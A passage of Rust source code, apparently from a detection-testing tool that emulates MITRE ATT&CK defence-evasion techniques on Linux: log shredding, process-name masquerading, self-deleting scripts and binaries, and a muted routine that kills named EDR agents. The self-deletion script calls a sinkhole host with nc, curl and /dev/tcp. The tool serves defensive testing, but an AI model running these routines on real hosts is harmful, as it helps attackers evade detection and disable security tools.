                                file_name.to_string(),
                                "shred -n 3".to_string(),
                                true,
                            ));
                            writeln!(log, "[OK] Successfully shredded: {file_name}").unwrap();
                        }
                        Ok(output) => {
                            let stderr = String::from_utf8_lossy(&output.stderr);
                            writeln!(log, "[FAIL] shred failed for {file_name}: {stderr}").unwrap();
                            deletion_results.push((
                                file_name.to_string(),
                                "shred -n 3".to_string(),
                                false,
                            ));
                        }
                        Err(e) => {
                            writeln!(log, "[FAIL] Failed to execute shred for {file_name}: {e}")
                                .unwrap();
                            deletion_results.push((
                                file_name.to_string(),
                                "shred -n 3".to_string(),
                                false,
                            ));
                        }
                    }
                }

                // Method 2: wipe (if available or force mode)
                if use_wipe_for_file {
                    if force_mode && !wipe_available {
                        info!(
                            "[T1070.004] [FORCE] Attempting wipe despite not being found on PATH"
                        );
                    }
                    info!("Wiping file: {file_name}");
                    writeln!(log, "Deleting {file_name} using wipe -f").unwrap();

                    let wipe_output = Command::new("wipe").args(["-f", file_path]).output().await;

                    match wipe_output {
                        Ok(output) if output.status.success() => {
                            deletion_results.push((
                                file_name.to_string(),
                                "wipe -f".to_string(),
                                true,
                            ));
                            writeln!(log, "[OK] Successfully wiped: {file_name}").unwrap();
                        }
                        Ok(_) => {
                            deletion_results.push((
                                file_name.to_string(),
                                "wipe -f".to_string(),
                                false,
                            ));
                            writeln!(log, "[FAIL] wipe failed for {file_name}").unwrap();
                        }
                        Err(e) => {
                            writeln!(log, "[FAIL] Failed to execute wipe for {file_name}: {e}")
                                .unwrap();
                            deletion_results.push((
                                file_name.to_string(),
                                "wipe -f".to_string(),
                                false,
                            ));
                        }
                    }
                }

                // Method 3: Simple rm -f
                if use_rm_for_file {
                    info!("Removing file: {file_name} (rm -f)");
                    writeln!(log, "Deleting {file_name} using rm -f").unwrap();

                    match fs::remove_file(file_path) {
                        Ok(_) => {
                            deletion_results.push((
                                file_name.to_string(),
                                "rm -f".to_string(),
                                true,
                            ));
                            writeln!(log, "[OK] Successfully removed: {file_name}").unwrap();
                        }
                        Err(e) => {
                            writeln!(log, "[FAIL] rm failed for {file_name}: {e}").unwrap();
                            deletion_results.push((
                                file_name.to_string(),
                                "rm -f".to_string(),
                                false,
                            ));
                        }
                    }
                }
            }

            writeln!(log).unwrap();

            // Phase 4: Log tampering simulation (if enabled)
            if simulate_log_tampering {
                info!("Phase 4: Simulating log tampering...");
                writeln!(log, "=== Phase 4: Log Tampering Simulation ===").unwrap();

                let fake_log_dir = format!("{test_dir}/fake_logs");
                fs::create_dir(&fake_log_dir)
                    .map_err(|e| format!("Failed to create fake log directory: {e}"))?;

                // Create fake log files
                let log_files = vec!["auth.log", "syslog", "secure.log", "access.log"];

                for log_name in &log_files {
                    let log_path = format!("{fake_log_dir}/{log_name}");
                    let fake_content = "Nov  5 12:34:56 testhost systemd[1]: Started session.\n\
                         Nov  5 12:35:01 testhost CRON[12345]: pam_unix(cron:session): session opened\n\
                         Nov  5 12:35:02 testhost sudo: attacker : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash\n\
                         Nov  5 12:35:03 testhost EVIDENCE_OF_ATTACK: Suspicious activity detected\n\
                         Nov  5 12:35:04 testhost systemd[1]: Session closed.\n".to_string();

                    fs::write(&log_path, fake_content.as_bytes())
                        .map_err(|e| format!("Failed to create fake log: {e}"))?;

                    writeln!(log, "Created fake log: {log_name}").unwrap();
                }

                info!(
                    "Created {} fake log files, now deleting them to simulate tampering...",
                    log_files.len()
                );

                // Delete the fake logs to simulate tampering
                for log_name in &log_files {
                    let log_path = format!("{fake_log_dir}/{log_name}");

                    if shred_available && use_shred {
                        Command::new("shred")
                            .args(["-uvz", "-n", "3", &log_path])
                            .output()
                            .await
                            .ok();
                        writeln!(log, "Shredded fake log: {log_name}").unwrap();
                    } else {
                        fs::remove_file(&log_path).ok();
                        writeln!(log, "Deleted fake log: {log_name}").unwrap();
                    }
                }

                info!("Log tampering simulation complete");
                writeln!(
                    log,
                    "Log tampering simulation complete - {} fake logs created and deleted",
                    log_files.len()
                )
                .unwrap();
                writeln!(log).unwrap();
            }

            // Summary
            let successful_deletions = deletion_results
                .iter()
                .filter(|(_, _, success)| *success)
                .count();

            writeln!(log, "=== Summary ===").unwrap();
            writeln!(log, "Files created: {}", created_files.len()).unwrap();
            writeln!(log, "Files backed up: {}", created_files.len()).unwrap();
            writeln!(log, "Deletion attempts: {}", deletion_results.len()).unwrap();
            writeln!(log, "Successful deletions: {successful_deletions}").unwrap();
            writeln!(
                log,
                "Methods used: shred ({}), rm (true), wipe ({})",
                shred_available && use_shred,
                wipe_available
            )
            .unwrap();

            info!(
                "File deletion demonstration complete: {}/{} successful deletions",
                successful_deletions,
                deletion_results.len()
            );

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: format!(
                    "File deletion complete: {}/{} files securely deleted using shred/wipe/rm, {} files backed up for recovery",
                    successful_deletions,
                    deletion_results.len(),
                    created_files.len()
                ),
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            info!("Starting file deletion technique cleanup...");

            // Restore backed up files before cleanup (demonstration of reversibility)
            let backup_dir = artifacts.iter().find(|a| a.contains("deletion_backup"));
            let test_dir = artifacts.iter().find(|a| a.contains("deletion_test"));

            if let (Some(backup), Some(test)) = (backup_dir, test_dir) {
                if Path::new(backup).exists() && Path::new(test).exists() {
                    info!("Restoring backed up files from {backup} to {test}");

                    if let Ok(entries) = fs::read_dir(backup) {
                        for entry in entries.flatten() {
                            let file_name = entry.file_name();
                            let dest_path = format!("{}/{}", test, file_name.to_string_lossy());

                            if fs::copy(entry.path(), &dest_path).is_ok() {
                                info!("Restored: {}", file_name.to_string_lossy());
                            }
                        }
                    }
                }
            }

            remove_artifacts(artifacts)?;
            info!("File deletion technique cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1036-PROC: Process Name Masquerading
// =============================================================================
// Uses prctl(PR_SET_NAME) to change process name at runtime, mimicking
// system processes to evade detection. Based on ttp-bench patterns.

use log::debug;

/// The name a process can take: the first 15 bytes of `target` (the
/// kernel's comm), and nothing a shell's single quotes would not hold.
fn masquerade_name(target: &str) -> Result<String, String> {
    if target.is_empty() || target.chars().any(|c| c.is_control() || c == '\'') {
        return Err("target_name must be a process name with no quote or control character".to_string());
    }
    let mut name = String::new();
    for c in target.chars() {
        if name.len() + c.len_utf8() > 15 {
            break;
        }
        name.push(c);
    }
    Ok(name)
}

pub struct ProcessMasquerading {}

#[async_trait]
impl AttackTechnique for ProcessMasquerading {
    fn info(&self) -> Technique {
        Technique {
            id: "T1036-PROC".to_string(),
            name: "Process Name Masquerading".to_string(),
            description: "Changes process name at runtime using prctl(PR_SET_NAME) to mimic \
                legitimate system processes like [kworker], [migration], sshd, or systemd. \
                Creates a child process that renames itself and performs suspicious activity \
                while appearing as a system process. Based on ttp-bench masquerading patterns."
                .to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save masquerading log".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_masquerade.log".to_string()),
                },
                TechniqueParameter {
                    name: "target_name".to_string(),
                    description: "Process name to masquerade as".to_string(),
                    required: false,
                    default: Some("[kworker/0:1]".to_string()),
                },
            ],
            detection: "Monitor for: prctl syscalls with PR_SET_NAME, process name changes \
                via /proc/self/comm, mismatched process names vs executable paths, kernel \
                thread names from userspace processes, comm field changes in process accounting."
                .to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            const DEFAULT_LOG: &str = "/tmp/signalbench_masquerade.log";
            let requested_log = param(config, "log_file");

            let target_name = config
                .parameters
                .get("target_name")
                .cloned()
                .unwrap_or_else(|| "[kworker/0:1]".to_string());
            let truncated_name = masquerade_name(&target_name)?;

            debug!("[T1036-PROC] Starting Process Masquerading technique");
            debug!("[T1036-PROC] Target name: {}", target_name);

            // List of suspicious process names to masquerade as
            let masquerade_targets = vec![
                "[kworker/0:1]",
                "[migration/0]",
                "[rcu_sched]",
                "[watchdog/0]",
                "sshd",
                "systemd",
                "polkitd",
                "rsyslogd",
                "crond",
                "atd",
            ];

            if dry_run {
                info!("[DRY RUN] Would perform process name masquerading:");
                info!("[DRY RUN] - Primary target: {}", target_name);
                info!(
                    "[DRY RUN] - Would masquerade as {} different process names",
                    masquerade_targets.len()
                );
                for name in &masquerade_targets {
                    info!("[DRY RUN] - Would rename process to: {}", name);
                }
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: format!("DRY RUN: Would masquerade as {}", target_name),
                    artifacts: vec![requested_log.unwrap_or_else(|| DEFAULT_LOG.to_string())],
                    cleanup_required: false,
                });
            }

            // Made before this process renames itself: an error up to here
            // changes nothing.  The script is in a directory of this run's
            // own (rc safety S19: bash read /tmp/signalbench_masq_child.sh
            // for 8 s as root, whoever owned it).
            let mut run = RunFiles::new();
            let work_dir = run.dir(None, "/tmp/signalbench_masq")?;
            let (_, mut log) = run.log(requested_log.as_deref(), DEFAULT_LOG)?;
            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;
            // Create a script that renames itself, spawns children, and runs longer.
            // Each renamed child writes a stage file and attempts a TCP connect
            // so the process is observably doing things a real kworker/sshd/crond
            // would not: the connect breaks the kernel-thread invariant
            // ("[kworker] does not open user-space sockets") that behavioural
            // detection rules key on.
            let script_path = format!("{work_dir}/signalbench_masq_child.sh");
            run.script(&script_path, &masquerade_script(&truncated_name, &sinkhole_ip, &work_dir))?;
            let c_name = std::ffi::CString::new(truncated_name.as_str())
                .map_err(|e| format!("Invalid process name: {}", e))?;

            writeln!(log, "# SignalBench Process Masquerading").unwrap();
            writeln!(log, "# MITRE ATT&CK Technique: T1036 - Masquerading").unwrap();
            writeln!(log, "# Timestamp: {}", chrono::Local::now()).unwrap();
            writeln!(
                log,
                "# --------------------------------------------------------\n"
            )
            .unwrap();

            // Get current process info
            let pid = std::process::id();
            let original_comm = fs::read_to_string("/proc/self/comm")
                .unwrap_or_else(|_| "unknown".to_string())
                .trim()
                .to_string();

            writeln!(log, "Original process name: {}", original_comm).unwrap();
            writeln!(log, "PID: {}", pid).unwrap();
            writeln!(log).unwrap();

            info!("[T1036-PROC] Original process name: {}", original_comm);

            // Method 1: Direct prctl via libc
            writeln!(log, "=== Method 1: prctl(PR_SET_NAME) ===").unwrap();

            let result = unsafe { libc::prctl(libc::PR_SET_NAME, c_name.as_ptr()) };

            if result == 0 {
                let new_comm = fs::read_to_string("/proc/self/comm")
                    .unwrap_or_else(|_| "unknown".to_string())
                    .trim()
                    .to_string();

                writeln!(log, "prctl(PR_SET_NAME, '{}') - SUCCESS", truncated_name).unwrap();
                writeln!(log, "New /proc/self/comm: {}", new_comm).unwrap();
                info!("[T1036-PROC] Process renamed to: {}", new_comm);
            } else {
                writeln!(log, "prctl(PR_SET_NAME) - FAILED").unwrap();
            }

            // Method 2: Write to /proc/self/comm
            writeln!(log, "\n=== Method 2: Write to /proc/self/comm ===").unwrap();

            for name in &masquerade_targets[..3] {
                debug!("[T1036-PROC] Attempting to rename to: {}", name);

                let truncated = if name.len() > 15 { &name[..15] } else { name };

                match fs::write("/proc/self/comm", truncated) {
                    Ok(_) => {
                        writeln!(log, "Write '{}' to /proc/self/comm - SUCCESS", truncated)
                            .unwrap();

                        // Read back to verify
                        if let Ok(current) = fs::read_to_string("/proc/self/comm") {
                            writeln!(log, "Verified: {}", current.trim()).unwrap();
                        }
                    }
                    Err(e) => {
                        writeln!(log, "Write '{}' to /proc/self/comm - FAILED: {}", name, e)
                            .unwrap();
                    }
                }
            }

            // Method 3: Spawn multiple child processes with masqueraded names (extended runtime)
            writeln!(
                log,
                "\n=== Method 3: Spawn masqueraded child processes (extended runtime) ==="
            )
            .unwrap();

            let _ = Command::new("chmod")
                .args(["+x", &script_path])
                .output()
                .await;

            // Start the masqueraded process chain
            info!("[T1036-PROC] Spawning masqueraded child processes with extended runtime...");
            let child_result = Command::new("bash")
                .args([&script_path])
                .limit(Duration::from_secs(30))
                .output()
                .await;

            match child_result {
                Ok(_) => {
                    writeln!(log, "Spawned masqueraded child process chain - SUCCESS").unwrap();
                    writeln!(log, "Child processes ran for ~5 seconds with names: {}, kworker, apache2, sshd, crond", truncated_name).unwrap();
                }
                Err(e) => {
                    writeln!(log, "Spawn child - FAILED: {}", e).unwrap();
                }
            }

            // Restore original name
            writeln!(log, "\n=== Restoring original process name ===").unwrap();

            let orig_cname = std::ffi::CString::new(original_comm.as_str())
                .unwrap_or_else(|_| std::ffi::CString::new("signalbench").unwrap());

            unsafe {
                libc::prctl(libc::PR_SET_NAME, orig_cname.as_ptr());
            }
            // and the main thread's, should this task have moved to another
            let _ = fs::write("/proc/self/comm", &original_comm);

            let final_comm = fs::read_to_string("/proc/self/comm")
                .unwrap_or_else(|_| "unknown".to_string())
                .trim()
                .to_string();

            writeln!(log, "Restored to: {}", final_comm).unwrap();
            info!("[T1036-PROC] Process name restored to: {}", final_comm);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: format!(
                    "Successfully masqueraded process as '{}' and restored to original",
                    target_name
                ),
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!("[T1036-PROC] Starting cleanup");

            remove_artifacts(artifacts)?;
            info!("[T1036-PROC] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1070.004-SELF: Self-Deleting Binary Pattern
// =============================================================================
// Demonstrates the self-deleting binary pattern where a process deletes its
// own executable while running. Based on ttp-bench techniques.

pub struct SelfDeletingBinary {}

#[async_trait]
impl AttackTechnique for SelfDeletingBinary {
    fn info(&self) -> Technique {
        Technique {
            id: "T1070.004-SELF".to_string(),
            name: "Self-Deleting Binary Pattern".to_string(),
            description: "Demonstrates the self-deleting binary evasion technique where a \
                running process unlinks its own executable from disk, leaving only the \
                in-memory image. This is a common malware technique to evade forensic \
                analysis. Creates a copy of a test binary, executes it, and has it delete \
                itself whilst running. Based on ttp-bench patterns."
                .to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save execution log".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_self_delete.log".to_string()),
                },
                TechniqueParameter {
                    name: "work_dir".to_string(),
                    description: "Working directory for test binaries. Default: a new private directory, /tmp/signalbench_self_delete_<random>. A directory you name is created (0700), or, if it exists, must be yours and not writable by anyone else".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_self_delete".to_string()),
                },
            ],
            detection: "Monitor for: unlink syscalls on /proc/self/exe paths, processes \
                with deleted executable indicators, '[deleted]' suffix in /proc/*/exe links, \
                file deletions immediately after execution, missing executable files for \
                running processes."
                .to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            const DEFAULT_LOG: &str = "/tmp/signalbench_self_delete.log";
            const WORK_DIR: &str = "/tmp/signalbench_self_delete";
            let requested_log = param(config, "log_file");
            let requested_dir = param(config, "work_dir");

            debug!("[T1070.004-SELF] Starting Self-Deleting Binary technique");

            if dry_run {
                let work_dir = requested_dir.unwrap_or_else(|| format!("{WORK_DIR}_<random>"));
                info!("[DRY RUN] Would demonstrate self-deleting binary pattern:");
                info!("[DRY RUN] - Create work directory: {}", work_dir);
                info!("[DRY RUN] - Create test script that deletes itself");
                info!("[DRY RUN] - Execute and monitor /proc/self/exe status");
                info!("[DRY RUN] - Network activity targets sinkhole.signalbench.sigre.xyz (fallback 198.135.184.22); on fallback, traffic is unidirectional (send-only)");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would demonstrate self-deleting binary pattern; network targets resolve sinkhole.signalbench.sigre.xyz (fallback 198.135.184.22)".to_string(),
                    artifacts: vec![
                        requested_log.unwrap_or_else(|| DEFAULT_LOG.to_string()),
                        work_dir,
                    ],
                    cleanup_required: false,
                });
            }

            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;

            // A directory of this run's own: bash reads the script from it as
            // it goes, for longer than its 3 s sleep (rc safety S5: from a
            // /tmp/signalbench_self_delete another user had made, that was
            // whatever they put there).
            let mut run = RunFiles::new();
            let work_dir = run.dir(requested_dir.as_deref(), WORK_DIR)?;
            let (_, mut log) = run.log(requested_log.as_deref(), DEFAULT_LOG)?;

            writeln!(log, "# SignalBench Self-Deleting Binary Pattern").unwrap();
            writeln!(
                log,
                "# MITRE ATT&CK Technique: T1070.004 - Indicator Removal: File Deletion"
            )
            .unwrap();
            writeln!(log, "# Timestamp: {}", chrono::Local::now()).unwrap();
            writeln!(
                log,
                "# --------------------------------------------------------\n"
            )
            .unwrap();

            // Method 1: Shell script that deletes itself
            writeln!(log, "=== Method 1: Self-deleting shell script ===").unwrap();

            let script_path = format!("{}/signalbench_self_delete_test.sh", work_dir);
            let marker_path = run.claim(&format!("{}/self_delete_marker.txt", work_dir))?;

            let script_content = format!(
                r#"#!/bin/bash
# SignalBench self-deleting script demonstration
SCRIPT_PATH="$0"
MARKER="{marker_path}"

# Record our PID and exe link status before deletion
echo "PID: $$" > "$MARKER"
echo "Script path: $SCRIPT_PATH" >> "$MARKER"
echo "Before deletion:" >> "$MARKER"
ls -la "$SCRIPT_PATH" >> "$MARKER" 2>&1
readlink -f /proc/$$/exe >> "$MARKER" 2>&1

# NETWORK ACTIVITY FIRST: Generate telemetry before self-deletion
# This creates a connection pattern that EDR can correlate with the deletion
echo "" >> "$MARKER"
echo "Performing network activity before deletion..." >> "$MARKER"
timeout 2 nc -zv {sinkhole_ip} 443 2>&1 >> "$MARKER" || true
timeout 2 curl -s -m 2 http://{sinkhole_ip}/beacon 2>&1 >> "$MARKER" || true
timeout 2 bash -c 'echo "C2" > /dev/tcp/{sinkhole_ip}/4444' 2>/dev/null || true
echo "Network activity complete" >> "$MARKER"

# Extended delay before deletion for detection window
sleep 3

# Delete ourselves while running
rm -f "$SCRIPT_PATH"

# Record status after deletion
echo "" >> "$MARKER"
echo "After deletion:" >> "$MARKER"
ls -la "$SCRIPT_PATH" >> "$MARKER" 2>&1
echo "Exit code of ls: $?" >> "$MARKER"

# Check /proc/self/exe now shows (deleted)
readlink -f /proc/$$/exe >> "$MARKER" 2>&1

# Extended runtime after deletion for better detection window
sleep 3

echo "Script completed while deleted from disk" >> "$MARKER"
"#
            );

            run.script(&script_path, &script_content)?;

            let _ = Command::new("chmod")
                .args(["+x", &script_path])
                .output()
                .await;

            writeln!(log, "Created self-deleting script: {}", script_path).unwrap();
            info!("[T1070.004-SELF] Created test script: {}", script_path);

            let is_fallback = sinkhole_ip == crate::techniques::SINKHOLE_IP_FALLBACK;

            // Execute the script
            if is_fallback {
                // Fire-and-forget: network lines in script use || true; ignore exit code
                let _ = Command::new("bash")
                    .args([&script_path])
                    .limit(Duration::from_secs(60))
                    .output()
                    .await;
                // Lightweight marker readback — retain observability even in fallback mode
                if !Path::new(&script_path).exists() {
                    debug!("[T1070.004-SELF] [fallback] Script deleted itself from disk");
                }
                if let Ok(marker_content) = fs::read_to_string(&marker_path) {
                    debug!(
                        "[T1070.004-SELF] [fallback] Marker first line: {}",
                        marker_content.lines().next().unwrap_or("(empty)")
                    );
                }
            } else {
                let exec_result = Command::new("bash")
                    .args([&script_path])
                    .limit(Duration::from_secs(60))
                    .output()
                    .await;

                match exec_result {
                    Ok(output) => {
                        writeln!(log, "Execution completed with status: {}", output.status)
                            .unwrap();

                        // Check if script deleted itself
                        if !Path::new(&script_path).exists() {
                            writeln!(log, "Script successfully deleted itself while running")
                                .unwrap();
                            info!("[T1070.004-SELF] Script deleted itself successfully");
                        }

                        // Read the marker file for details
                        if let Ok(marker_content) = fs::read_to_string(&marker_path) {
                            writeln!(log, "\nMarker file contents:").unwrap();
                            writeln!(log, "{}", marker_content).unwrap();
                        }
                    }
                    Err(e) => {
                        writeln!(log, "Execution failed: {}", e).unwrap();
                    }
                }
            }

            // Method 2: Demonstrate /proc/self/exe checking
            writeln!(log, "\n=== Method 2: Check current process exe status ===").unwrap();

            let our_exe = fs::read_link("/proc/self/exe")
                .map(|p| p.to_string_lossy().to_string())
                .unwrap_or_else(|_| "unknown".to_string());

            writeln!(log, "Current process /proc/self/exe: {}", our_exe).unwrap();

            if our_exe.contains("(deleted)") {
                writeln!(log, "[DETECTED] Current binary shows as deleted!").unwrap();
            } else {
                writeln!(log, "Current binary exists on disk").unwrap();
            }

            // Method 3: Create and run a C program that deletes itself
            writeln!(log, "\n=== Method 3: Compiled binary self-deletion ===").unwrap();

            let c_source = format!("{}/signalbench_self_delete.c", work_dir);
            let c_binary = run.claim(&format!("{}/signalbench_self_delete_bin", work_dir))?;
            let c_marker = run.claim(&format!("{}/c_binary_marker.txt", work_dir))?;

            let c_code = format!(
                r#"#include <stdio.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>

int main(int argc, char *argv[]) {{
    FILE *marker = fopen("{}", "w");
    if (!marker) return 1;
    
    fprintf(marker, "PID: %d\n", getpid());
    fprintf(marker, "Binary path: %s\n", argv[0]);
    
    char exe_link[256];
    ssize_t len = readlink("/proc/self/exe", exe_link, sizeof(exe_link)-1);
    if (len > 0) {{
        exe_link[len] = '\0';
        fprintf(marker, "Before deletion /proc/self/exe: %s\n", exe_link);
    }}
    
    // Delete ourselves
    if (unlink(argv[0]) == 0) {{
        fprintf(marker, "unlink() succeeded - binary deleted\n");
    }} else {{
        fprintf(marker, "unlink() failed\n");
    }}
    
    // Check exe link after deletion
    len = readlink("/proc/self/exe", exe_link, sizeof(exe_link)-1);
    if (len > 0) {{
        exe_link[len] = '\0';
        fprintf(marker, "After deletion /proc/self/exe: %s\n", exe_link);
    }}
    
    // Continue running after deletion
    sleep(1);
    fprintf(marker, "Continued running after self-deletion\n");
    
    fclose(marker);
    return 0;
}}
"#,
                c_marker
            );

            run.write(&c_source, c_code.as_bytes())?;

            // Try to compile
            let compile_result = Command::new("gcc")
                .args(["-o", &c_binary, &c_source])
                .output()
                .await;

            match compile_result {
                Ok(output) if output.status.success() => {
                    writeln!(log, "Compiled self-deleting binary: {}", c_binary).unwrap();

                    // Execute the binary
                    let exec_result = Command::new(&c_binary).output().await;

                    match exec_result {
                        Ok(_) => {
                            if !Path::new(&c_binary).exists() {
                                writeln!(log, "Binary successfully deleted itself").unwrap();
                                info!("[T1070.004-SELF] Compiled binary deleted itself");
                            }

                            if let Ok(marker_content) = fs::read_to_string(&c_marker) {
                                writeln!(log, "\nC binary marker contents:").unwrap();
                                writeln!(log, "{}", marker_content).unwrap();
                            }
                        }
                        Err(e) => {
                            writeln!(log, "Binary execution failed: {}", e).unwrap();
                        }
                    }
                }
                Ok(output) => {
                    let stderr = String::from_utf8_lossy(&output.stderr);
                    writeln!(log, "Compilation failed: {}", stderr).unwrap();
                    writeln!(log, "(gcc may not be installed)").unwrap();
                }
                Err(e) => {
                    writeln!(log, "Compilation error: {}", e).unwrap();
                }
            }

            writeln!(log, "\n=== Summary ===").unwrap();
            writeln!(
                log,
                "Self-deleting binary pattern demonstrated successfully"
            )
            .unwrap();

            info!("[T1070.004-SELF] Technique complete");

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: format!("Successfully demonstrated self-deleting binary pattern in {work_dir}"),
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!("[T1070.004-SELF] Starting cleanup");

            remove_artifacts(artifacts)?;

            info!("[T1070.004-SELF] Cleanup complete");
            Ok(())
        })
    }
}

// ---------------------------------------------------------------------------
// T1562.001 -- Impair Defenses: Disable or Modify Tools
// ---------------------------------------------------------------------------
//
// Pre-ransomware "kill the EDR" pattern called out in 2025 CISA advisories
// as the canonical first action of every Linux ransomware operator.  The
// technique iterates a list of well-known EDR / AV / observability process
// names and attempts three different shutdown vectors against each:
//
//   1. pkill -f <name>          -- signal-based termination
//   2. systemctl stop <name>    -- service-manager shutdown
//   3. kill -9 <pid>            -- SIGKILL via pgrep lookup (guarded)
//
// IMPORTANT operational caveat: on a host that actually runs CrowdStrike /
// Carbon Black / Wazuh / etc., this technique WILL attempt to terminate
// those agents.  That is the test value.  On a host without those agents
// the calls fail harmlessly -- the EDR signal lives in the process-exec
// telemetry generated by the attempts, not in their success.
//
// No persistent artefacts are created beyond a single log file under
// /tmp/signalbench_t1562_001_<session>.log; cleanup removes that file.
//

pub struct DisableSecurityTools {}

const T1562_001_DEFAULT_TARGETS: &[&str] = &[
    "falcon-sensor",
    "cbagentd",
    "wazuh-agent",
    "clamav",
    "osquery",
    "sysdig",
    "falco",
    "carbonblackd",
    "s1agent",
    "xagt",
    "traps_pmd",
];

#[async_trait]
impl AttackTechnique for DisableSecurityTools {
    fn info(&self) -> Technique {
        Technique {
            id: "T1562.001".to_string(),
            name: "Disable or Modify Tools".to_string(),
            description: "[IN DESIGN -- MUTED] Attempts the canonical pre-ransomware \
                          'kill the EDR' sequence against a curated list of \
                          well-known endpoint security agent processes \
                          (CrowdStrike Falcon, Carbon Black, SentinelOne, Cortex \
                          XDR, Wazuh, ClamAV, osquery, Sysdig, Falco, and \
                          others).  Currently MUTED -- execute() short-circuits \
                          with a banner and does not perform any kills.  See \
                          docs/TECHNIQUES.md: the technique \
                          works too well in chain mode (ALL_CAPS / \
                          defense_evasion) -- after the EDR is killed, every \
                          subsequent technique in the chain produces no \
                          telemetry.  Real implementation preserved in the \
                          source for rollback once chain-aware sequencing is \
                          designed.".to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "process_names".to_string(),
                    description: "Comma-separated override of the EDR / AV process \
                                  name list to target (default: the built-in set \
                                  of 11 well-known agents)".to_string(),
                    required: false,
                    default: None,
                },
            ],
            detection: "Monitor for: pkill / kill -9 / systemctl stop invocations \
                        targeting endpoint-security agent process names \
                        (falcon-sensor, cbagentd, wazuh-agent, clamav, osquery, \
                        sysdig, falco, carbonblackd, s1agent, xagt, traps_pmd, \
                        and any tenant-specific equivalents).  Any of these \
                        commands run by a non-root user, by a parent process that \
                        isn't systemd / the package manager, or in rapid sequence \
                        against multiple agent names should be treated as a \
                        critical pre-ransomware indicator.  CISA 2025 advisory \
                        coverage is mature; most EDR products surface this \
                        natively without custom rules.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec![],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    #[allow(unreachable_code, unused_variables, unused_assignments)]
    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            // ============================================================
            // [IN DESIGN -- MUTED] T1562.001 DisableSecurityTools
            // ============================================================
            // Short-circuit at execute() entry.  Reason: in chain mode
            // (signalbench category ALL_CAPS / defense_evasion) this
            // technique successfully kills the host's EDR / XDR agent
            // (Cortex XDR, CrowdStrike Falcon, Wazuh).  Every technique
            // that runs afterwards in the chain produces zero telemetry
            // because the agent that would have generated it is dead.
            //
            // The mute is NOT overridable by --force or by dry_run --
            // consistent with the PamBackdoor / AccountManipulation
            // guards: --force is for production-safety speed bumps,
            // not for forcing a known-broken technique to run.
            //
            // Rollback when chain-aware sequencing is implemented: remove
            // this banner + return block, drop the
            // #[allow(unreachable_code)] attribute on the function, and
            // correct docs/TECHNIQUES.md.
            // ============================================================
            println!(
                "\n\
                 ============================================================\n\
                 [IN DESIGN] T1562.001 DisableSecurityTools is MUTED\n\
                 Reason: in chain mode it kills the EDR before downstream\n\
                 techniques can produce telemetry.  See docs/TECHNIQUES.md.\n\
                 ============================================================\n"
            );
            info!(
                "[T1562.001] MUTED at execute() entry -- see \
                 docs/TECHNIQUES.md"
            );
            return Ok(SimulationResult {
                technique_id: "T1562.001".to_string(),
                // false: the technique performed no actions, so reporting
                // success would mislead any caller that checks the flag.
                success: false,
                message: "T1562.001 DisableSecurityTools is muted (IN DESIGN). \
                          No processes were touched.  See \
                          docs/TECHNIQUES.md."
                    .to_string(),
                artifacts: vec![],
                cleanup_required: false,
            });

            // ============================================================
            // ORIGINAL IMPLEMENTATION -- unreachable while muted, preserved
            // verbatim so rollback is a clean revert.  Do not modify below.
            // ============================================================

            let session_id = Uuid::new_v4().to_string().replace('-', "");
            let log_path = format!("/tmp/signalbench_t1562_001_{session_id}.log");

            // Resolve the target list -- env override or the built-in default.
            let targets: Vec<String> = match config.parameters.get("process_names") {
                Some(s) if !s.trim().is_empty() => s
                    .split(',')
                    .map(|t| t.trim().to_string())
                    .filter(|t| !t.is_empty())
                    .collect(),
                _ => T1562_001_DEFAULT_TARGETS
                    .iter()
                    .map(|s| s.to_string())
                    .collect(),
            };

            if dry_run {
                info!(
                    "[DRY RUN] T1562.001 would attempt to kill {} EDR / AV processes:",
                    targets.len()
                );
                for t in &targets {
                    info!("[DRY RUN]   pkill -f {t}");
                    info!("[DRY RUN]   systemctl stop {t}");
                    info!("[DRY RUN]   kill -9 $(pgrep {t})  [only if pgrep finds a PID]");
                }
                return Ok(SimulationResult {
